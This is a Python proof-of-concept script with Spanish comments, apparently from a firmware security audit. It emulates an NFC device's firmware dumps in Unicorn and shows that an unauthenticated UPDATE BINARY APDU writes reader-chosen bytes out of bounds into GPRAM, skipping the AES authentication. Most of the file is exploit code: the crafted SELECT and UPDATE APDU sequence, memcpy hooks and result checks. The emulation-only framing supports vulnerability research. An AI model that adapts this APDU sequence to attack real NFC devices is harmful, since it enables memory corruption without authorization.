#!/usr/bin/env python3
# PoC educativa F-10 — Escritura fuera de límites en el parser APDU NFC (UPDATE BINARY)
#
# Qué demuestra (EMULACIÓN Unicorn, sin hardware ni radio):
#   En `nfc_t4t_session_loop` (0x18C4) el comando UPDATE BINARY (INS 0xD6) escribe en
#       dest = 0x11000000 (GPRAM/CACHE) + 256*P1 + P2
#   copiando `Lc` bytes del lector, con P1, P2 y Lc tomados DIRECTAMENTE del APDU y SIN comprobar
#   que el destino caiga dentro del fichero T4T (falta un clamp). Un lector NFC sin autenticar
#   (SELECT + UPDATE del camino T4T estándar, que NO pasa por el challenge-response AES) escribe en
#   una dirección de GPRAM elegida por él = escritura relativa arbitraria.
#
# Esta PoC fija un offset grande (256*P1+P2) muy por encima de un fichero NDEF pequeño y confirma
#   que el `memcpy` real del firmware aterriza EXACTAMENTE donde dicta el lector. No transmite nada.
#
# Uso:  flash_original.bin (@0x0), rom_original.bin (@0x10000000), ram_original.bin (@0x20000000)
#       en el directorio de trabajo;  python3 nfc_f10_poc.py
from unicorn import *
from unicorn.arm_const import *

flash = open("flash_original.bin", "rb").read()
rom   = open("rom_original.bin",   "rb").read()
ram0  = open("ram_original.bin",   "rb").read()

uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
def mmap(a, sz):
    sz = (sz + 0xfff) & ~0xfff
    uc.mem_map(a, sz); return sz
mmap(0x0, len(flash));         uc.mem_write(0x0, flash)
mmap(0x10000000, len(rom));    uc.mem_write(0x10000000, rom)
mmap(0x11000000, 0x4000)                               # GPRAM / CACHE  (v7 = 0x11000000)
mmap(0x20000000, len(ram0));   uc.mem_write(0x20000000, ram0)
PERI = set()

F_LOOP = 0x18c4
POLL   = 0xb0e4                 # nfc_rx_poll_read_pkt(a1, buf)
TX     = 0xcc54                 # app_ssi1_tx_load_start_wait (NOP; solo SW de respuesta)
MEMCPY = 0x7a18                 # memcpy___(dest, src, len)   <- la escritura OOB
DISPATCH = 0x2980               # nfc_cmd_dispatch_aes_auth (no debe ejecutarse)
STATE3 = 0xb170
STUBS_NOP = [0x6e2c, 0xaf7c, 0xcb80, 0xbf04, 0xa79c, 0xcc54, 0xcfe4, 0xc43c, 0x9b60, 0xb5f0, 0xd684, 0xd49a]

A1   = 0x20000800
CTX  = 0x20003c48               # v6
CTX_AUTH = CTX + 2
GATE_NFC = 0x20002b95           # off_1E30 modo NFC
CACHE = 0x11000000              # v7 (off_1B58)

# parámetros de ataque: destino controlado por el lector, muy lejos de un NDEF pequeño
ATK_P1, ATK_P2 = 0x1F, 0xF0     # offset = 256*0x1F + 0xF0 = 0x1FF0 (8176 B) -> claramente fuera del fichero
ATK_DATA = b"OOB-WRITE-F10!!!"  # 16 B marcador
EXPECT_DEST = CACHE + 256 * ATK_P1 + ATK_P2

uc.mem_write(GATE_NFC, b"\x01")
uc.mem_write(CTX, b"\x00" * 0x100)
uc.mem_write(A1, b"\x00" * 0x20)
uc.mem_write(A1 + 4, b"\x00")
# rellenar la zona destino con 0x00 para ver el marcador aterrizar
uc.mem_write(EXPECT_DEST, b"\x00" * 64)

def apdu(b0, cla, ins, p1, p2, lc, data=b""):
    return bytes([b0, cla, ins, p1, p2, lc]) + data
Q = [
  ("SEL-app",   apdu(0x02, 0x00, 0xA4, 0x04, 0x00, 0x02, b"\x3f\x00")),
  ("SEL-file1", apdu(0x02, 0x00, 0xA4, 0x00, 0x00, 0x02, b"\xE1\x03")),
  ("UPDATE-OOB", apdu(0x02, 0x00, 0xD6, ATK_P1, ATK_P2, len(ATK_DATA), ATK_DATA)),
]

events = []; auth_writes = []; memcpys = []; dispatch_hit = []
def ret(lr=None):
    if lr is None: lr = uc.reg_read(UC_ARM_REG_LR)
    uc.reg_write(UC_ARM_REG_PC, lr | 1)

poll_i = [0]
def hook_code(uc, addr, size, ud):
    if addr == POLL:
        buf = uc.reg_read(UC_ARM_REG_R1)
        if poll_i[0] < len(Q):
            name, data = Q[poll_i[0]]; poll_i[0] += 1
            uc.mem_write(buf, data)
            events.append(("POLL->%s" % name, "buf=%#x len=%d auth(v6+2)=%d"
                           % (buf, len(data), uc.mem_read(CTX_AUTH, 1)[0])))
            uc.reg_write(UC_ARM_REG_R0, len(data)); ret()
        else:
            events.append(("POLL-vacio", "stop")); uc.emu_stop()
        return
    if addr == MEMCPY:
        dest = uc.reg_read(UC_ARM_REG_R0); src = uc.reg_read(UC_ARM_REG_R1); ln = uc.reg_read(UC_ARM_REG_R2)
        # solo nos interesan las copias a GPRAM/CACHE (la escritura del UPDATE)
        if 0x11000000 <= dest < 0x11010000:
            memcpys.append((dest, src, ln))
            events.append(("memcpy->GPRAM", "dest=%#x src=%#x len=%d auth(v6+2)=%d"
                           % (dest, src, ln, uc.mem_read(CTX_AUTH, 1)[0])))
        return   # NO stub: dejar que el memcpy real se ejecute
    if addr == DISPATCH:
        dispatch_hit.append(1)
        events.append(("!!! AUTH DISPATCH", "pc=%#x" % addr))
        uc.reg_write(UC_ARM_REG_R0, 0); ret(); return
    if addr == STATE3:
        a1 = uc.reg_read(UC_ARM_REG_R0); uc.mem_write(a1 + 1, b"\x0c")
        events.append(("STATE3 activacion", "a1[1]<-12 (3->4)")); ret(); return
    if addr in STUBS_NOP:
        uc.reg_write(UC_ARM_REG_R0, 0); ret(); return

def hook_authwrite(uc, access, addr, size, value, ud):
    if addr <= CTX_AUTH < addr + size:
        auth_writes.append((uc.reg_read(UC_ARM_REG_PC), value))

def hook_unmapped(uc, access, addr, size, value, ud):
    page = addr & ~0xfff
    if page not in PERI:
        PERI.add(page)
        try: uc.mem_map(page, 0x1000)
        except: pass
    return True

uc.hook_add(UC_HOOK_CODE, hook_code)
uc.hook_add(UC_HOOK_MEM_WRITE, hook_authwrite, begin=CTX_AUTH, end=CTX_AUTH)
uc.hook_add(UC_HOOK_MEM_READ_UNMAPPED | UC_HOOK_MEM_WRITE_UNMAPPED | UC_HOOK_MEM_FETCH_UNMAPPED, hook_unmapped)

uc.reg_write(UC_ARM_REG_SP, 0x20004c00)
uc.reg_write(UC_ARM_REG_LR, 0xfffffff1)
uc.reg_write(UC_ARM_REG_R0, A1)
for r in (UC_ARM_REG_R1, UC_ARM_REG_R2, UC_ARM_REG_R3): uc.reg_write(r, 0)

print("ataque: UPDATE BINARY P1=%#x P2=%#x Lc=%d data=%r" % (ATK_P1, ATK_P2, len(ATK_DATA), ATK_DATA))
print("destino esperado (controlado por el lector) = 0x11000000 + 256*P1 + P2 = %#x" % EXPECT_DEST)
print("=" * 72)
try:
    uc.emu_start(F_LOOP | 1, 0, count=3_000_000)
except UcError as e:
    print("UcError:", e, "pc=%#x" % uc.reg_read(UC_ARM_REG_PC))

print("=" * 72)
for tag, msg in events:
    print("  %-20s %s" % (tag, msg))
print("=" * 72)
print("RESULT:")
print("  escrituras al flag de auth (v6+2):", auth_writes if auth_writes else "NINGUNA")
oob = [m for m in memcpys if m[0] == EXPECT_DEST]
if oob:
    dest, src, ln = oob[0]
    landed = bytes(uc.mem_read(dest, len(ATK_DATA)))
    print("  >>> OOB WRITE CONFIRMADO: memcpy real a dest=%#x (= el que dicta el lector), len=%d" % (dest, ln))
    print("      bytes aterrizados en %#x = %r  (coincide con el ataque: %s)"
          % (dest, landed, landed == ATK_DATA))
    print("      sin clamp: el destino lo elige P1/P2 del lector; valores mayores escriben más lejos")
    print("  >>> auth(v6+2) = 0 (nunca se autenticó)" if not auth_writes else "  >>> hubo auth")
else:
    print("  no se observó el memcpy OOB a GPRAM (dest esperado %#x)" % EXPECT_DEST)
print("  nfc_cmd_dispatch_aes_auth ejecutado?:",
      "SI (fallo)" if dispatch_hit else "NO -> ningun codigo de autenticacion corrio")
